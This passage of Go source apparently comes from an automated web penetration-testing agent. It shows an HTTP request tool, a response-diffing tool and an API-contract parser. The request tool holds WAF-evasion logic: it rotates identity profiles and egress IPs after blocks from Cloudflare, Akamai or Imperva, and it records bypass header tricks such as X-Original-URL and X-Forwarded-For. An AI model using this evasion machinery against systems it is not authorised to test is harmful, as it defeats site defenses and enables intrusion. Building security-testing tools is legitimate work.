								state.cookies[cookieHost] = mergeCookiesByName(state.cookies[cookieHost], hopCookies)
								state.mu.Unlock()
							}
							for _, c := range hopCookies {
								ckNames = append(ckNames, c.Name)
							}
						}
						redirectHops = append(redirectHops, map[string]any{
							"hop":           len(via),
							"status_code":   stCode,
							"location":      locHdr,
							"method_before": prevMethod,
							"method_after":  newMethod,
							"body_dropped":  bodyDropped,
							"set_cookies":   ckNames,
						})
						prevMethod = newMethod
					}
					return nil
				}
			}

			start := time.Now()
			resp, err := reqClient.Do(req)
			elapsed := time.Since(start).Milliseconds()
			if err != nil {
				return toolErrorf("HTTP 请求执行失败: %v (耗时: %dms)", err, elapsed), nil
			}
			defer resp.Body.Close()

			if u != nil {
				if newCookies := resp.Cookies(); len(newCookies) > 0 {
					state.mu.Lock()
					state.cookies[u.Host] = mergeCookiesByName(state.cookies[u.Host], newCookies)
					state.mu.Unlock()
					persistTaskSession(t.taskID, args.Session, state)
				}
			}

			maxBodyBytes := int64(512 * 1024)
			if fb := int64(EffectiveMaxFieldBytes()); fb > maxBodyBytes {
				maxBodyBytes = fb
			}
			bodyBytes, isSSE, err := readBoundedHTTPBody(resp, maxBodyBytes, 2*time.Second)
			if err != nil {
				return toolErrorf("读取响应失败: %v", err), nil
			}

			respHeaders := make(map[string]string)
			for k, vals := range resp.Header {
				respHeaders[k] = strings.Join(vals, ", ")
			}

			previewCap := 4000
			if tLim := EffectiveTruncateLimit(); tLim > 0 && tLim < previewCap {
				previewCap = tLim
			}
			bodyPreview := string(bodyBytes)
			truncated := false
			if len(bodyPreview) > previewCap {
				bodyPreview = truncateUTF8Bytes(bodyPreview, previewCap) + fmt.Sprintf("\n... [响应过长截断，全长 %d 字节]", len(bodyBytes))
				truncated = true
			}

			outRes := map[string]any{
				"status_code":          resp.StatusCode,
				"status":               resp.Status,
				"proto":                resp.Proto,
				"elapsed_ms":           elapsed,
				"effective_url":        resp.Request.URL.String(),
				"session_jar":          sharedTaskJarPath(t.taskID, t.runDir, args.Session),
				"proxied_through_burp": proxyURL != "",
				"is_sse":               isSSE,
				"response_length":      len(bodyBytes),
				"truncated":            truncated,
				"headers":              respHeaders,
				"body":                 bodyPreview,
			}
			if appliedBypass != nil {
				outRes["applied_winning_bypass"] = appliedBypass
			}
			if len(redirectHops) > 0 {
				outRes["redirect_chain"] = redirectHops
				for _, h := range redirectHops {
					if dropped, _ := h["body_dropped"].(bool); dropped && t.taskID > 0 {
						sc, _ := h["status_code"].(int)
						locStr, _ := h["location"].(string)
						GetTaskBlackboard(t.taskID).RecordFailure(FailureClassification{
							Class:     FailRedirectMethodDrop,
							Pivots:    []string{"follow_final_route_directly", "preserve_method_307_308", "switch_query_or_cookie_carrier"},
							Directive: fmt.Sprintf("HTTP %d redirect dropped %s body on hop to %s; retry final destination directly or move payload.", sc, method, locStr),
						})
						break
					}
				}
			}
			if t.taskID > 0 {
				tb := GetTaskBlackboard(t.taskID)
				reqHost := extractHostFromRawURL(rawURL)
				prof := opsec.ActiveProfileForTarget(t.taskID, reqHost)
				epPath := "/"
				if u != nil && u.Path != "" {
					epPath = u.Path
				}
				ctSent := ""
				hdrTrick := ""
				for hk, hv := range args.Headers {
					lhk := strings.ToLower(strings.TrimSpace(hk))
					if lhk == "content-type" {
						ctSent = strings.TrimSpace(hv)
					} else if lhk == "x-original-url" || lhk == "x-rewrite-url" || lhk == "x-forwarded-for" || lhk == "x-http-method-override" || lhk == "x-custom-ip-authorization" {
						hdrTrick = hk + ": " + hv
					}
				}
				methodDropped := false
				for _, hop := range redirectHops {
					if bd, _ := hop["body_dropped"].(bool); bd {
						methodDropped = true
						break
					}
				}
				fcSample := bodyPreview
				if methodDropped {
					fcSample = "redirect dropped method POST->GET\n" + fcSample
				}
				allowCatchAll := resp.StatusCode >= 400 && resp.StatusCode != http.StatusNotFound
				fc := ClassifyFailureCatchAll(resp.StatusCode, respHeaders, fcSample, allowCatchAll)
				if fc.Class == FailHumanChallenge {
					if clr := t.maybeTriggerHumanClearance(ctx, rawURL, resp.StatusCode, fc, true); clr != nil {
						outRes["human_clearance"] = clr
						if clr.Resolved {
							state = getTaskSessionClientForRun(t.taskID, t.runDir, args.Session, timeout, proxyURL)
							var retryBody io.Reader
							if len(args.Body) > 0 && method != "GET" && method != "HEAD" {
								retryBody = strings.NewReader(args.Body)
							}
							if retryReq, rErr := http.NewRequestWithContext(ctx, method, rawURL, retryBody); rErr == nil {
								prepareSessionHTTPRequest(retryReq, state, args.Headers, true)
								if rt := t.CRSRuntime(); rt != nil {
									for _, art := range rt.PeekAuthArtifacts() {
										if strings.TrimSpace(art.Value) == "" {
											continue
										}
										hk := strings.TrimSpace(art.Header)
										if hk == "" && art.Kind == "cookie" {
											hk = "Cookie"
										}
										if hk != "" && retryReq.Header.Get(hk) == "" {
											retryReq.Header.Set(hk, art.Value)
										}
									}
								}
								if retryResp, dErr := reqClient.Do(retryReq); dErr == nil && retryResp != nil {
									rb, retrySSE, _ := readBoundedHTTPBody(retryResp, maxBodyBytes, 2*time.Second)
									_ = retryResp.Body.Close()
									retryHeaders := make(map[string]string, len(retryResp.Header))
									for k, vals := range retryResp.Header {
										retryHeaders[k] = strings.Join(vals, ", ")
									}
									retryPreview := string(rb)
									retryTruncated := false
									if len(retryPreview) > previewCap {
										retryPreview = truncateUTF8Bytes(retryPreview, previewCap) + fmt.Sprintf("\n... [响应过长截断，全长 %d 字节]", len(rb))
										retryTruncated = true
									}
									outRes["post_clearance_status_code"] = retryResp.StatusCode
									outRes["post_clearance_body"] = retryPreview
									outRes["status_code"] = retryResp.StatusCode
									outRes["body"] = retryPreview
									outRes["headers"] = retryHeaders
									outRes["response_length"] = len(rb)
									outRes["truncated"] = retryTruncated
									outRes["is_sse"] = retrySSE
									if retryResp.Request != nil && retryResp.Request.URL != nil {
										outRes["effective_url"] = retryResp.Request.URL.String()
									}
									resp.StatusCode = retryResp.StatusCode
									respHeaders = retryHeaders
									bodyPreview = retryPreview
									retryAllowCatchAll := retryResp.StatusCode >= 400 && retryResp.StatusCode != http.StatusNotFound
									fc = ClassifyFailureCatchAll(retryResp.StatusCode, retryHeaders, string(rb), retryAllowCatchAll)
								}
							}
						}
					}
				}
				if fc.Class != FailNone {
					outRes["block_classification"] = fc
					if RecordTargetGuardSignal(t.taskID, reqHost, resp.StatusCode, fc.Class, fc.RetryAfterSec, bodyPreview) {
						outRes["auth_lockout_guard_tripped"] = true
					}
					tb.RecordFailure(fc)
					tb.RecordAttemptOutcome(AttemptOutcome{
						Host:            reqHost,
						WAFVendor:       fc.WAFVendor,
						EndpointPattern: epPath,
						ToolName:        "http_request",
						Class:           fc.Class,
						Success:         false,
						Technique:       method + " " + ctSent + " " + hdrTrick,
						ContentType:     ctSent,
						HeaderTrick:     hdrTrick,
						ProxyNode:       proxyURL,
						IdentityProfile: prof.ID,
						ElapsedMs:       elapsed,
						Directive:       fc.Directive,
						ErrorSample:     bodyPreview,
					})
					sumAfter := tb.QueryHostIntelligence(reqHost, epPath)
					if fc.Class == FailFingerprintBlock || strings.Contains(strings.ToLower(fc.WAFVendor), "cloudflare") || strings.Contains(strings.ToLower(fc.WAFVendor), "akamai") || strings.Contains(strings.ToLower(fc.WAFVendor), "imperva") {
						nextProf := opsec.RotateTargetProfile(t.taskID, reqHost)
						outRes["rotated_identity_profile"] = nextProf.ID
					}
					if (fc.Class == FailWAFBlock || fc.Class == FailRateLimited || fc.Class == FailFingerprintBlock) && sumAfter.ConsecutiveBlocks >= 2 {
						if triggerEgressRotate(t.taskID, reqHost, string(fc.Class)) {
							outRes["egress_rotated"] = true
						}
					}
				} else if resp.StatusCode >= 200 && resp.StatusCode < 300 {
					RecordTargetGuardSuccess(t.taskID, reqHost)
					sum := tb.QueryHostIntelligence(reqHost, epPath)
					if sum.ConsecutiveBlocks > 0 {
						tb.RecordBreakthrough(reqHost, sum.KnownWAF, epPath, "http_request", method+" "+ctSent+" "+hdrTrick, "", ctSent, hdrTrick, proxyURL, prof.ID)
					}
				}
			}
			return jsonResult(outRes)
		},
	)
}

// ============================================================================
// 3. Semantic Recursive JSON Tree Diffing & Volatile Filtering (diff_responses)
// ============================================================================

var volatileFieldPattern = regexp.MustCompile(`(?i)^(timestamp|time|created_at|updated_at|date|nonce|csrf|token|_t|req_id|request_id|trace_id|span_id|session_id|uuid|etag)$`)
var sensitiveKeyPattern = regexp.MustCompile(`(?i)(role|admin|is_admin|privilege|permission|auth|credential|secret|token|password|hash|credit|balance|uid|user_id|internal|flag|key)`)

type jsonDiffReport struct {
	AddedFields     map[string]any               `json:"added_fields,omitempty"`
	RemovedFields   map[string]any               `json:"removed_fields,omitempty"`
	TypeMismatches  map[string]map[string]string `json:"type_mismatches,omitempty"`
	ValueChanges    map[string]map[string]any    `json:"value_changes,omitempty"`
	SensitiveShifts []string                     `json:"sensitive_shifts,omitempty"`
}

func stripVolatileFields(v any) any {
	switch val := v.(type) {
	case map[string]any:
		clean := make(map[string]any)
		for k, child := range val {
			if !volatileFieldPattern.MatchString(k) {
				clean[k] = stripVolatileFields(child)
			}
		}
		return clean
	case []any:
		clean := make([]any, len(val))
		for i, child := range val {
			clean[i] = stripVolatileFields(child)
		}
		return clean
	default:
		return v
	}
}

func diffJSONRecursive(path string, a, b any, rep *jsonDiffReport) {
	if a == nil && b == nil {
		return
	}
	if a == nil && b != nil {
		rep.AddedFields[path] = b
		if sensitiveKeyPattern.MatchString(path) {
			rep.SensitiveShifts = append(rep.SensitiveShifts, fmt.Sprintf("敏感字段新增/泄露 [%s]: %v", path, b))
		}
		return
	}
	if a != nil && b == nil {
		rep.RemovedFields[path] = a
		return
	}

	typeA := fmt.Sprintf("%T", a)
	typeB := fmt.Sprintf("%T", b)
	if typeA != typeB {
		rep.TypeMismatches[path] = map[string]string{"type_a": typeA, "type_b": typeB}
		return
	}

	switch valA := a.(type) {
	case map[string]any:
		valB := b.(map[string]any)
		allKeys := make(map[string]bool)
		for k := range valA {
			allKeys[k] = true
		}
		for k := range valB {
			allKeys[k] = true
		}
		for k := range allKeys {
			subPath := k
			if path != "" {
				subPath = path + "." + k
			}
			childA, hasA := valA[k]
			childB, hasB := valB[k]
			if !hasA && hasB {
				rep.AddedFields[subPath] = childB
				if sensitiveKeyPattern.MatchString(subPath) {
					rep.SensitiveShifts = append(rep.SensitiveShifts, fmt.Sprintf("敏感字段新增/泄露 [%s]: %v", subPath, childB))
				}
			} else if hasA && !hasB {
				rep.RemovedFields[subPath] = childA
			} else {
				diffJSONRecursive(subPath, childA, childB, rep)
			}
		}
	case []any:
		valB := b.([]any)
		minLen := len(valA)
		if len(valB) < minLen {
			minLen = len(valB)
		}
		for i := 0; i < minLen; i++ {
			subPath := fmt.Sprintf("%s[%d]", path, i)
			diffJSONRecursive(subPath, valA[i], valB[i], rep)
		}
		if len(valA) > len(valB) {
			for i := len(valB); i < len(valA); i++ {
				rep.RemovedFields[fmt.Sprintf("%s[%d]", path, i)] = valA[i]
			}
		} else if len(valB) > len(valA) {
			for i := len(valA); i < len(valB); i++ {
				subPath := fmt.Sprintf("%s[%d]", path, i)
				rep.AddedFields[subPath] = valB[i]
				if sensitiveKeyPattern.MatchString(subPath) {
					rep.SensitiveShifts = append(rep.SensitiveShifts, fmt.Sprintf("敏感数组元素新增 [%s]: %v", subPath, valB[i]))
				}
			}
		}
	default:
		if !reflect.DeepEqual(a, b) {
			rep.ValueChanges[path] = map[string]any{"val_a": a, "val_b": b}
			if sensitiveKeyPattern.MatchString(path) {
				rep.SensitiveShifts = append(rep.SensitiveShifts, fmt.Sprintf("敏感状态变更 [%s]: %v -> %v", path, a, b))
			}
		}
	}
}

func (t *ToolSet) diffResponses() actool.CoreTool {
	return readTool(
		"diff_responses",
		"【语义级差分推断引擎（Cairn 0-day / IDOR / 状态机异常核心）】对比两组响应的结构、语义字段、状态码及耗时差异。\n"+
			"核心优势：\n"+
			"1. 智能 JSON 树递归差分：自动剥离动态挥发字段（时间戳/Nonce/CSRF/UUID），杜绝虚假报警。\n"+
			"2. 敏感权限漂移识别：精准捕获身份属性变异（如 role: user -> admin、is_admin: true、未授权数据块显现）。\n"+
			"3. 文本行上下文差分：非 JSON 响应自动降级为清洗行对比并嗅探错误堆栈/语法异常。\n"+
			"返回：结构化差异树、敏感权限漂移清单、长度变动及高置信漏洞判定。",
		obj(map[string]any{
			"text_a":  str("基线/响应 A 内容（如低权限或正常输入）"),
			"text_b":  str("对照/响应 B 内容（如高权限或变异 Payload）"),
			"label_a": str("A 标签（默认 Baseline A）"),
			"label_b": str("B 标签（默认 Variant B）"),
		}, "text_a", "text_b"),
		func(_ context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				TextA  string `json:"text_a"`
				TextB  string `json:"text_b"`
				LabelA string `json:"label_a"`
				LabelB string `json:"label_b"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			labelA := args.LabelA
			if labelA == "" {
				labelA = "Baseline (A)"
			}
			labelB := args.LabelB
			if labelB == "" {
				labelB = "Variant (B)"
			}

			lenA := len(args.TextA)
			lenB := len(args.TextB)
			diffLen := lenB - lenA

			// 尝试 JSON 语义树对比
			var jsonA, jsonB any
			errA := json.Unmarshal([]byte(args.TextA), &jsonA)
			errB := json.Unmarshal([]byte(args.TextB), &jsonB)

			if errA == nil && errB == nil {
				cleanA := stripVolatileFields(jsonA)
				cleanB := stripVolatileFields(jsonB)

				rep := &jsonDiffReport{
					AddedFields:     make(map[string]any),
					RemovedFields:   make(map[string]any),
					TypeMismatches:  make(map[string]map[string]string),
					ValueChanges:    make(map[string]map[string]any),
					SensitiveShifts: []string{},
				}

				diffJSONRecursive("", cleanA, cleanB, rep)

				verdict := "JSON 结构完全一致（已剔除动态时间戳与 Nonce）"
				if len(rep.SensitiveShifts) > 0 {
					verdict = fmt.Sprintf("【高危】捕获 %d 处敏感权限/身份状态漂移！检测到未授权数据或角色越权嫌疑: %s", len(rep.SensitiveShifts), strings.Join(rep.SensitiveShifts, " ; "))
				} else if len(rep.AddedFields) > 0 || len(rep.RemovedFields) > 0 {
					verdict = fmt.Sprintf("发现结构性字段增删（新增 %d 字段，减少 %d 字段），可能存在逻辑分支跳变", len(rep.AddedFields), len(rep.RemovedFields))
				} else if len(rep.ValueChanges) > 0 {
					verdict = fmt.Sprintf("发现 %d 处字段值差异，业务状态发生局部更新", len(rep.ValueChanges))
				}

				return jsonResult(map[string]any{
					"engine":              "semantic_json_tree",
					"label_a":             labelA,
					"label_b":             labelB,
					"length_delta_bytes":  diffLen,
					"volatile_filtered":   true,
					"sensitive_shifts":    rep.SensitiveShifts,
					"added_fields":        rep.AddedFields,
					"removed_fields":      rep.RemovedFields,
					"type_mismatches":     rep.TypeMismatches,
					"value_changes":       rep.ValueChanges,
					"value_changes_count": len(rep.ValueChanges),
					"verdict":             verdict,
				})
			}

			// 非 JSON 文本对比
			linesA := strings.Split(args.TextA, "\n")
			linesB := strings.Split(args.TextB, "\n")

			setA := make(map[string]bool)
			for _, l := range linesA {
				t := strings.TrimSpace(l)
				if t != "" {
					setA[t] = true
				}
			}

			var addedInB []string
			for _, l := range linesB {
				t := strings.TrimSpace(l)
				if t != "" && !setA[t] {
					if len(addedInB) < 15 {
						addedInB = append(addedInB, t)
					}
				}
			}

			similarity := 100.0
			maxLen := float64(lenA)
			if float64(lenB) > maxLen {
				maxLen = float64(lenB)
			}
			if maxLen > 0 {
				similarity = (1.0 - (float64(absInt(diffLen)) / maxLen)) * 100.0
				if similarity < 0 {
					similarity = 0
				}
			}

			return jsonResult(map[string]any{
				"engine":             "line_text_diff",
				"label_a":            labelA,
				"label_b":            labelB,
				"length_a":           lenA,
				"length_b":           lenB,
				"length_delta_bytes": diffLen,
				"similarity_pct":     fmt.Sprintf("%.2f%%", similarity),
				"is_identical":       args.TextA == args.TextB,
				"added_in_b_sample":  addedInB,
				"anomaly_verdict":    diffVerdict(diffLen, similarity, addedInB),
			})
		},
	)
}

func absInt(x int) int {
	if x < 0 {
		return -x
	}
	return x
}

func diffVerdict(delta int, sim float64, added []string) string {
	if sim > 98.0 && delta == 0 {
		return "无显著差异：响应基本完全一致"
	}
	if sim < 40.0 {
		return "显著结构性差异：响应内容大幅改变（可能触发了不同业务逻辑、异常页面或鉴权拦截）"
	}
	if len(added) > 0 {
		sample := strings.Join(added, " ")
		lower := strings.ToLower(sample)
		if strings.Contains(lower, "error") || strings.Contains(lower, "syntax") || strings.Contains(lower, "exception") || strings.Contains(lower, "sql") {
			return "高危异常嫌疑：新增内容中检测到错误/异常堆栈或语法线索，极可能存在输入注入或边界破坏"
		}
		if strings.Contains(lower, "token") || strings.Contains(lower, "auth") || strings.Contains(lower, "admin") || strings.Contains(lower, "uid") {
			return "鉴权/敏感信息泄露嫌疑：新增内容中检测到权限或身份标识字段"
		}
	}
	return fmt.Sprintf("存在局部差异：长度变动 %d 字节，需结合上下文判定", delta)
}

// ============================================================================
// 4. API Contract Schema Introspection (api_contract)
// ============================================================================

func (t *ToolSet) apiContract() actool.CoreTool {
	return readTool(
		"api_contract",
		"【API 契约解析器（攻击面地图与全端点提取）】自动解析目标开放的 OpenAPI 2.0 / 3.0 / Swagger JSON 或 GraphQL Introspection 结构。\n"+
			"直接提取目标的所有 API 路径、HTTP 方法、参数位置（Query/Path/Header/Body）、类型及鉴权要求。\n"+
			"支持通过 URL 抓取或直接传入 JSON 文本解析，输出结构化端点清单供快速覆盖与注入探测。",
		obj(map[string]any{
			"url":           str("Swagger/OpenAPI 文档地址（如 http://target.com/swagger/v1/swagger.json）"),
			"base_url":      str("可选：用于将相对 API 路径解析为完整 URL 并写入资产/模糊测试队列的基础地址"),
			"contract_json": str("直接传入 OpenAPI/Swagger/GraphQL 的 JSON 格式文本"),
		}),
		func(ctx context.Context, in json.RawMessage) (actool.Result, error) {
			var args struct {
				URL          string `json:"url"`
				BaseURL      string `json:"base_url"`
				ContractJSON string `json:"contract_json"`
			}
			if err := json.Unmarshal(in, &args); err != nil {
				return toolErrorf("参数解析失败: %v", err), nil
			}

			content := strings.TrimSpace(args.ContractJSON)
			if content == "" && args.URL != "" {
				targetURL := strings.TrimSpace(args.URL)
				if !strings.HasPrefix(targetURL, "http://") && !strings.HasPrefix(targetURL, "https://") {
					targetURL = "http://" + targetURL
				}
				rel, perr := t.preflightProgramHTTP(ctx, http.MethodGet, targetURL)
				if perr != nil {
					return toolError("【范围安全拦截】" + perr.Error()), nil
				}
				defer rel()
				if err := verifyProxiedTargetIPs(ctx, t.taskID, targetURL); err != nil {
					return toolError("【SSRF/范围安全拦截】" + err.Error()), nil
				}
				client, cerr := t.buildHTTPClient(nil, true, false, 15*time.Second)
				if cerr != nil {
					return toolErrorf("构建安全 HTTP 客户端失败: %v", cerr), nil
				}
				req, rerr := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
				if rerr != nil {
					return toolErrorf("构建契约请求失败: %v", rerr), nil
				}
				resp, err := client.Do(req)
				if err != nil {
					return toolErrorf("抓取契约失败: %v", err), nil
				}
				defer resp.Body.Close()
				contractMaxBytes := int64(4 * 1024 * 1024)
				if tLim := int64(EffectiveTruncateLimit()) * 256; tLim > contractMaxBytes {
					contractMaxBytes = tLim
				}
				b, _ := io.ReadAll(io.LimitReader(resp.Body, contractMaxBytes))
				content = string(b)
			}

			if content == "" {
				return toolError("需提供 url 或 contract_json"), nil
			}

			var root map[string]any
			if err := json.Unmarshal([]byte(content), &root); err != nil {
				// Non-JSON input: try Python ingest parser (YAML OpenAPI / WSDL SOAP / .proto)
				ingestScript := resolveSkillScript("skills", "api-fuzz-brain", "scripts", "api_surface_ingest.py")
				tmpSpec, terr := os.CreateTemp("", "artex_contract_*")
				if terr == nil {
					_, _ = tmpSpec.WriteString(content)
					_ = tmpSpec.Close()
					defer os.Remove(tmpSpec.Name())
					if outB, perr := t.runTaskPythonTool(ctx, filepath.Dir(tmpSpec.Name()), []string{ingestScript, "--contract-file", tmpSpec.Name(), "--base-url", args.BaseURL}, nil); perr == nil {
						var surf struct {
							BaseURL   string `json:"base_url"`
							Endpoints []struct {
								Path         string           `json:"path"`
								Method       string           `json:"method"`
								Summary      string           `json:"summary"`
								AuthRequired bool             `json:"auth_required"`
								ContentType  string           `json:"content_type"`
								Parameters   []map[string]any `json:"parameters"`
							} `json:"endpoints"`
						}
						if json.Unmarshal(outB, &surf) == nil && len(surf.Endpoints) > 0 {
							bURL := strings.TrimSpace(args.BaseURL)
							if bURL == "" {
								bURL = surf.BaseURL
							}
							upCnt, qCnt, fCnt := 0, 0, 0
							for _, ep := range surf.Endpoints {
								var pNames []string
								for _, pm := range ep.Parameters {
									if pn, _ := pm["name"].(string); pn != "" {
										pNames = append(pNames, pn)
									}
								}
								var cts []string
								if ep.ContentType != "" {
									cts = []string{ep.ContentType}
								}
								up, q, fwd := t.ingestDiscoveredEndpoint(ctx, ep.Path, ep.Method, "api_contract", pNames, ep.AuthRequired, bURL, CRSSeedEndpoint{ContentTypes: cts})
								if up {
									upCnt++
								}
								if q {
									qCnt++
								}
								fCnt += fwd
							}
							return jsonResult(map[string]any{
								"total_endpoints":      len(surf.Endpoints),
								"endpoints":            surf.Endpoints,
								"ingested_assets":      upCnt,
								"queued_crs_endpoints": qCnt,
								"forwarded_to_fuzzers": fCnt,
							})
						}
					}
				}
				return toolErrorf("契约 JSON/YAML/WSDL/Proto 解析失败: %v", err), nil
			}

			type Endpoint struct {
				Path         string           `json:"path"`
				Method       string           `json:"method"`
				Summary      string           `json:"summary,omitempty"`
				AuthRequired bool             `json:"auth_required,omitempty"`
				ContentTypes []string         `json:"content_types,omitempty"`
				Parameters   []map[string]any `json:"parameters,omitempty"`
			}

			resolveRef := func(ref string) map[string]any {
				if !strings.HasPrefix(ref, "#/") {
					return nil
				}
				var cur any = root
				for _, part := range strings.Split(strings.TrimPrefix(ref, "#/"), "/") {
					part = strings.ReplaceAll(strings.ReplaceAll(part, "~1", "/"), "~0", "~")
					m, ok := cur.(map[string]any)
					if !ok {
						return nil
					}
					cur = m[part]
				}
				if res, ok := cur.(map[string]any); ok {
					return res
				}
				return nil
			}

			maxSchemaFields := 256
			if fb := EffectiveMaxFieldBytes(); fb > 0 {
				maxSchemaFields = max(64, min(4096, fb/64))
			}
			var collectSchemaFields func(schema map[string]any, prefix string, depth int, out *[]map[string]any)
			collectSchemaFields = func(schema map[string]any, prefix string, depth int, out *[]map[string]any) {
				if schema == nil || depth > 12 || len(*out) >= maxSchemaFields {
					return
				}
				if ref, ok := schema["$ref"].(string); ok {
					if target := resolveRef(ref); target != nil {
						collectSchemaFields(target, prefix, depth+1, out)
					}
					return
				}
				for _, comb := range []string{"allOf", "oneOf", "anyOf"} {
					if list, ok := schema[comb].([]any); ok {
						for _, item := range list {
							if sub, ok := item.(map[string]any); ok {
								collectSchemaFields(sub, prefix, depth+1, out)
							}
						}
					}
				}
				if props, ok := schema["properties"].(map[string]any); ok {
					reqSet := map[string]bool{}
					if reqs, ok := schema["required"].([]any); ok {
						for _, r := range reqs {
							if rs, ok := r.(string); ok {
								reqSet[rs] = true
							}
						}
					}
					for propName, rawProp := range props {
						pm, ok := rawProp.(map[string]any)
						if !ok {
							continue
						}
						if ref, ok := pm["$ref"].(string); ok {
							if target := resolveRef(ref); target != nil {
								pm = target
							}
						}
						fullName := propName
						if prefix != "" {
							fullName = prefix + "." + propName
						}
						typ, _ := pm["type"].(string)
						if typ == "object" {
							collectSchemaFields(pm, fullName, depth+1, out)
							continue
						}
						entry := map[string]any{
							"name": fullName,
							"in":   "body",
							"type": typ,
						}
						if reqSet[propName] {
							entry["required"] = true
						}
						if en, ok := pm["enum"]; ok {
							entry["enum"] = en
						}
						*out = append(*out, entry)
					}
				}
			}

			endpoints := []Endpoint{}

			if paths, ok := root["paths"].(map[string]any); ok {
				for p, pObj := range paths {
					methods, ok := pObj.(map[string]any)
					if !ok {
						continue
					}
					var pathLevelParams []any
					if plp, ok := methods["parameters"].([]any); ok {
						pathLevelParams = plp
					}
					for m, mObj := range methods {
						mLower := strings.ToLower(m)
						if mLower != "get" && mLower != "post" && mLower != "put" && mLower != "delete" && mLower != "patch" && mLower != "options" && mLower != "head" && mLower != "trace" {
							continue
						}
						ep := Endpoint{
							Path:   p,
							Method: strings.ToUpper(m),
						}
						appendParam := func(pItem any) {
							pm, ok := pItem.(map[string]any)
							if !ok {
								return
							}
							if ref, ok := pm["$ref"].(string); ok {
								if target := resolveRef(ref); target != nil {
									pm = target
								}
							}
							pType, _ := pm["type"].(string)
							if pType == "" {
								if sch, ok := pm["schema"].(map[string]any); ok {
									if sRef, ok := sch["$ref"].(string); ok {
										if target := resolveRef(sRef); target != nil {
											sch = target
										}
									}
									pType, _ = sch["type"].(string)
									if pIn, _ := pm["in"].(string); pIn == "body" {
										collectSchemaFields(sch, "", 0, &ep.Parameters)
										return
									}
								}
							}
							ep.Parameters = append(ep.Parameters, map[string]any{
								"name":     pm["name"],
								"in":       pm["in"],
								"type":     pType,
								"required": pm["required"],
							})
						}
						for _, pItem := range pathLevelParams {
							appendParam(pItem)
						}
						if det, ok := mObj.(map[string]any); ok {
							if s, ok := det["summary"].(string); ok {
								ep.Summary = s
							}
							if sec, ok := det["security"].([]any); ok && len(sec) > 0 {
								ep.AuthRequired = true
							} else if _, hasRootSec := root["security"]; hasRootSec {
								ep.AuthRequired = true
							}
							if params, ok := det["parameters"].([]any); ok {
								for _, pItem := range params {
									appendParam(pItem)
								}
							}
							if rb, ok := det["requestBody"].(map[string]any); ok {
								if ref, ok := rb["$ref"].(string); ok {
									if target := resolveRef(ref); target != nil {
										rb = target
									}
								}
								if contentObj, ok := rb["content"].(map[string]any); ok {
									for _, mt := range []string{"application/json", "application/x-www-form-urlencoded", "multipart/form-data", "application/xml", "text/xml", "application/graphql"} {
										if mtObj, ok := contentObj[mt].(map[string]any); ok {
											ep.ContentTypes = append(ep.ContentTypes, mt)
											if sch, ok := mtObj["schema"].(map[string]any); ok {
												collectSchemaFields(sch, "", 0, &ep.Parameters)
											}
										}
									}
								}
							}
						}
						endpoints = append(endpoints, ep)
					}
				}
			}
			if items, ok := root["item"].([]any); ok {
				var walkPostman func(list []any)
				walkPostman = func(list []any) {
					for _, rawIt := range list {
						it, ok := rawIt.(map[string]any)
						if !ok {
							continue
						}
						if sub, ok := it["item"].([]any); ok {
							walkPostman(sub)
							continue
						}
						reqObj, _ := it["request"].(map[string]any)
						method, _ := reqObj["method"].(string)
						if method == "" {
							method = "GET"
						}
						rawURL := ""
						switch uv := reqObj["url"].(type) {
						case string:
							rawURL = uv
						case map[string]any:
							rawURL, _ = uv["raw"].(string)
						}
						p := strings.SplitN(rawURL, "?", 2)[0]
						if strings.HasPrefix(p, "http://") || strings.HasPrefix(p, "https://") {
							if pu, perr := url.Parse(p); perr == nil {
								p = pu.Path
								if p == "" {
									p = "/"
								}
							}
						}
						summary, _ := it["name"].(string)
						_, hasAuth := reqObj["auth"]
						ep := Endpoint{
							Path:         p,
							Method:       strings.ToUpper(method),
							Summary:      summary,
							AuthRequired: hasAuth,
						}
						if uv, ok := reqObj["url"].(map[string]any); ok {
							if qlist, ok := uv["query"].([]any); ok {
								for _, rq := range qlist {
									if qm, ok := rq.(map[string]any); ok && qm["key"] != nil {
										ep.Parameters = append(ep.Parameters, map[string]any{"name": qm["key"], "in": "query", "type": "string"})
									}
								}
							}
						}
						if hlist, ok := reqObj["header"].([]any); ok {
							for _, rh := range hlist {
								if hm, ok := rh.(map[string]any); ok && hm["key"] != nil {
									if k, _ := hm["key"].(string); !strings.EqualFold(k, "Authorization") && !strings.EqualFold(k, "Cookie") {
										ep.Parameters = append(ep.Parameters, map[string]any{"name": k, "in": "header", "type": "string"})
									} else {
										ep.AuthRequired = true
									}
								}
							}
						}
						if bodyObj, ok := reqObj["body"].(map[string]any); ok {
							if mode, _ := bodyObj["mode"].(string); mode == "raw" {
								if rawTxt, _ := bodyObj["raw"].(string); rawTxt != "" {
									var jm map[string]any
									if json.Unmarshal([]byte(rawTxt), &jm) == nil {
										ep.ContentTypes = append(ep.ContentTypes, "application/json")
										for bk := range jm {
											ep.Parameters = append(ep.Parameters, map[string]any{"name": bk, "in": "json", "type": "string"})
										}
									} else if strings.HasPrefix(strings.TrimSpace(rawTxt), "<") {
										ep.ContentTypes = append(ep.ContentTypes, "application/xml")
									}
								}
							} else if mode == "urlencoded" || mode == "formdata" {
								ct := "application/x-www-form-urlencoded"
								if mode == "formdata" {
									ct = "multipart/form-data"
								}
								ep.ContentTypes = append(ep.ContentTypes, ct)
								if flist, ok := bodyObj[mode].([]any); ok {
									for _, rf := range flist {
										if fm, ok := rf.(map[string]any); ok && fm["key"] != nil {
											ep.Parameters = append(ep.Parameters, map[string]any{"name": fm["key"], "in": "form", "type": "string"})
										}
									}
								}
							}
						}
						endpoints = append(endpoints, ep)
					}
				}
				walkPostman(items)
			}

			var gqlSchema map[string]any
			if s, ok := root["__schema"].(map[string]any); ok {
				gqlSchema = s
			} else if dataObj, ok := root["data"].(map[string]any); ok {
				if s, ok := dataObj["__schema"].(map[string]any); ok {
					gqlSchema = s
				}
			}
			if gqlSchema != nil {
				typeByName := map[string]map[string]any{}
				if typesList, ok := gqlSchema["types"].([]any); ok {
					for _, rawT := range typesList {
						if tm, ok := rawT.(map[string]any); ok {
							if name, _ := tm["name"].(string); name != "" {
								typeByName[name] = tm
							}
						}
					}
				}
				for _, rootKey := range []string{"queryType", "mutationType"} {
					if rt, ok := gqlSchema[rootKey].(map[string]any); ok {
						rName, _ := rt["name"].(string)
						if rObj, ok := typeByName[rName]; ok {
							if fields, ok := rObj["fields"].([]any); ok {
								for _, rawF := range fields {
